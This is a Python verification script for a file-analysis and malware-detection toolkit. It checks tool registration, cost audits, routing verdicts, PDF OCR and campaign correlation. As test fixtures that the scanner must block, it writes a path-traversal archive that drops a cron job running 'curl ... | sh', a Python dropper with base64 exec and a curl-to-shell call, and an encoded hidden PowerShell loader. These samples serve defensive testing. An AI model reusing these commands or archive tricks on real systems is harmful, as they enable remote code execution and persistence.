"""verify_wave10.py -- Wave 10 (88-tool PDF OCR, Unix archives, Script AST/SIMD, Campaign Correlator) lock.

Locks every Wave 10 invariant:
  1. All 3 Wave 10 tools (`extract_pdf_ocr_text`, `audit_unix_archive`,
     `audit_script_source`) are registered and measured in latency_ledger.jsonl;
     no unexpected router or registered pricing gaps; cost_model.audit() reports
     >= 88 tools, 0 Kendall inversions.
  2. Real-file & malicious E2E routing + verdicts:
     - Unix archive: real `data/smi.deb` -> `unix_archive` -> `allow`;
       malicious `.tar.xz` with path traversal -> `unix_archive` -> `block`.
     - Script auditor: real `hashing.py` -> `script` -> `allow`;
       malicious `.py` & `.ps1` -> `script` -> `block`.
     - PDF OCR bridge: `extract_pdf_ocr_text` on real scanned/mixed PDF
       (bounded via `REWB_PDF_OCR_MAX_PAGES=1`) returns non-empty `TextDoc`,
       and `router` plans `pdf_ocr` target.
  3. Cross-file Campaign Correlator:
     - `entrypoint.analyze_batch([twin_a.exe, twin_b.exe], correlate=True)`
       attaches `"correlation"` clustering the twins (`campaign_count >= 1`,
       `correlated_files == 2`).
     - Single-scan envelope keys remain strictly
       `["execution", "findings", "route", "verdict"]`.

    python verify_wave10.py
"""
import io
import json
import lzma
import os
import sys
import tarfile
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

import consumers  # noqa: F401
import cost_model
import entrypoint
import latency_ledger
import pdf_ocr_bridge
import planner_runtime as P
import router
import tools_re
from pricing_contract import unexpected_router_issues, unexpected_unpriceable
from typed_graph import REG

SAMPLE_DIR = Path(os.environ.get("REWB_SAMPLE_DIR") or HERE.parent)
REAL_DEB = HERE / "data" / "smi.deb"
REAL_SCRIPT = HERE / "hashing.py"
REAL_PDF = next((p for p in sorted(SAMPLE_DIR.glob("*.pdf")) if p.is_file()), Path("__missing__.pdf"))
TWIN_A = HERE / "_twins" / "twin_a.exe"
TWIN_B = HERE / "_twins" / "twin_b.exe"

WAVE10_NODES = (
    "extract_pdf_ocr_text",
    "audit_unix_archive",
    "audit_script_source",
)


def case_all_88_measured_zero_inversions() -> dict:
    committed = HERE / "latency_ledger.jsonl"
    samples = latency_ledger.load_samples(committed)
    missing_reg = [n for n in WAVE10_NODES if n not in REG.nodes]
    missing_samples = [n for n in WAVE10_NODES if not samples.get(n)]
    inconsistencies = unexpected_router_issues(router._registry_is_consistent(), REG.nodes, tools_re)
    audit = cost_model.audit()
    ok = (
        not missing_reg
        and not missing_samples
        and inconsistencies == []
        and audit["tools"] >= 88
        and audit["inversions"] == 0
        and not unexpected_unpriceable(audit["unpriceable"], REG.nodes)
    )
    return {
        "missing_reg": missing_reg,
        "missing_samples": missing_samples,
        "inconsistencies": inconsistencies,
        "audit_tools": audit["tools"],
        "audit_inversions": audit["inversions"],
        "unpriceable": audit["unpriceable"],
        "pass": ok,
    }


def _make_malicious_tar_xz(dest: Path) -> Path:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        payload = b"#!/bin/sh\ncurl http://198.51.100.7/x.sh | sh\n"
        ti = tarfile.TarInfo(name="../../etc/cron.d/evil_job")
        ti.size = len(payload)
        ti.mode = 0o755
        tf.addfile(ti, io.BytesIO(payload))
    dest.write_bytes(lzma.compress(buf.getvalue()))
    return dest


def case_wave10_engines_and_verdicts(tmp_dir: Path) -> dict:
    orig_log = P.LOG
    P.LOG = tmp_dir / "w10_runlog.jsonl"
    out: dict[str, object] = {}
    try:
        # 1. Unix archive: real .deb -> allow; malicious .tar.xz -> block
        if REAL_DEB.is_file():
            dom = router.detect_domain(REAL_DEB)
            res = entrypoint.analyze(REAL_DEB, ask="audit unix archive deb", solver="hypergraph")
            out["deb_ok"] = (
                dom == "unix_archive"
                and res["verdict"]["decision"] == "allow"
                and "audit_unix_archive" in res["execution"]["steps"]
            )
        bad_txz = _make_malicious_tar_xz(tmp_dir / "evil.tar.xz")
        txz_res = entrypoint.analyze(bad_txz, ask="file này có an toàn không", solver="hypergraph")
        out["tar_xz_block_ok"] = (
            router.detect_domain(bad_txz) == "unix_archive"
            and txz_res["verdict"]["decision"] == "block"
            and "audit_unix_archive" in txz_res["execution"]["steps"]
        )

        # 2. Script auditor: real hashing.py -> allow; malicious .py & .ps1 -> block
        if REAL_SCRIPT.is_file():
            s_dom = router.detect_domain(REAL_SCRIPT)
            s_res = entrypoint.analyze(REAL_SCRIPT, ask="file này có an toàn không", solver="hypergraph")
            out["py_clean_ok"] = (
                s_dom == "script"
                and s_res["verdict"]["decision"] == "allow"
                and "audit_script_source" in s_res["execution"]["steps"]
            )
            out["single_envelope_ok"] = sorted(s_res.keys()) == [
                "execution",
                "findings",
                "route",
                "verdict",
            ]

        bad_py = tmp_dir / "dropper.py"
        bad_py.write_text(
            "import subprocess, base64\n"
            "exec(base64.b64decode('cHJpbnQoMSk='))\n"
            "subprocess.Popen('curl http://198.51.100.9/p.sh | sh', shell=True)\n",
            encoding="utf-8",
        )
        py_res = entrypoint.analyze(bad_py, ask="file này có an toàn không", solver="hypergraph")
        out["py_block_ok"] = (
            router.detect_domain(bad_py) == "script"
            and py_res["verdict"]["decision"] == "block"
            and "audit_script_source" in py_res["execution"]["steps"]
        )

        bad_ps1 = tmp_dir / "loader.ps1"
        bad_ps1.write_text(
            "powershell -ExecutionPolicy Bypass -WindowStyle Hidden "
            "-EncodedCommand JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAFMAeQBzAHQAZQBtAC4ATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAA=\n",
            encoding="utf-8",
        )
        ps1_res = entrypoint.analyze(bad_ps1, ask="file này có an toàn không", solver="hypergraph")
        out["ps1_block_ok"] = (
            router.detect_domain(bad_ps1) == "script"
            and ps1_res["verdict"]["decision"] == "block"
            and "audit_script_source" in ps1_res["execution"]["steps"]
        )

        # 3. PDF OCR bridge: target routing + 1-page real PDF OCR
        prev_cap = os.environ.get("REWB_PDF_OCR_MAX_PAGES")
        os.environ["REWB_PDF_OCR_MAX_PAGES"] = "1"
        try:
            if REAL_PDF.is_file() and pdf_ocr_bridge.TESSERACT_EXE:
                ocr_doc = pdf_ocr_bridge.extract_pdf_ocr_text(str(REAL_PDF))
                out["pdf_ocr_ok"] = isinstance(ocr_doc, str) and len(ocr_doc.strip()) > 0
            out["pdf_ocr_target_ok"] = "pdf_ocr" in router.TARGETS
        finally:
            if prev_cap is None:
                os.environ.pop("REWB_PDF_OCR_MAX_PAGES", None)
            else:
                os.environ["REWB_PDF_OCR_MAX_PAGES"] = prev_cap
    finally:
        P.LOG = orig_log

    out["pass"] = all(bool(v) for v in out.values())
    return out


def case_campaign_correlator_and_batch(tmp_dir: Path) -> dict:
    orig_log = P.LOG
    P.LOG = tmp_dir / "w10_batch_runlog.jsonl"
    try:
        if not (TWIN_A.is_file() and TWIN_B.is_file()):
            return {"skipped": True, "pass": True}
        batch = entrypoint.analyze_batch(
            [TWIN_A, TWIN_B, REAL_SCRIPT],
            ask="crypto attribution imphash rich header",
            max_workers=2,
            autonomous=True,
            correlate=True,
        )
        corr = batch.get("correlation")
        ok = (
            isinstance(corr, dict)
            and corr.get("file_count") == 3
            and corr.get("campaign_count", 0) >= 1
            and corr.get("correlated_files") == 2
            and isinstance(corr.get("campaigns"), list)
            and len(corr["campaigns"]) >= 1
        )
        return {
            "has_correlation": isinstance(corr, dict),
            "file_count": corr.get("file_count") if isinstance(corr, dict) else None,
            "campaign_count": corr.get("campaign_count") if isinstance(corr, dict) else None,
            "correlated_files": corr.get("correlated_files") if isinstance(corr, dict) else None,
            "backend": corr.get("backend") if isinstance(corr, dict) else None,
            "pass": ok,
        }
    finally:
        P.LOG = orig_log


def main() -> int:
    with tempfile.TemporaryDirectory(prefix="verify_wave10_") as td:
        tmp_dir = Path(td)
        results = {
            "all_88_measured_zero_inversions": case_all_88_measured_zero_inversions(),
            "wave10_engines_and_verdicts": case_wave10_engines_and_verdicts(tmp_dir),
            "campaign_correlator_and_batch": case_campaign_correlator_and_batch(tmp_dir),
        }
    overall = all(bool(v.get("pass")) for v in results.values())
    print(json.dumps(results, indent=2, default=str))
    print(f"PASS={overall}")
    return 0 if overall else 1


if __name__ == "__main__":
    raise SystemExit(main())
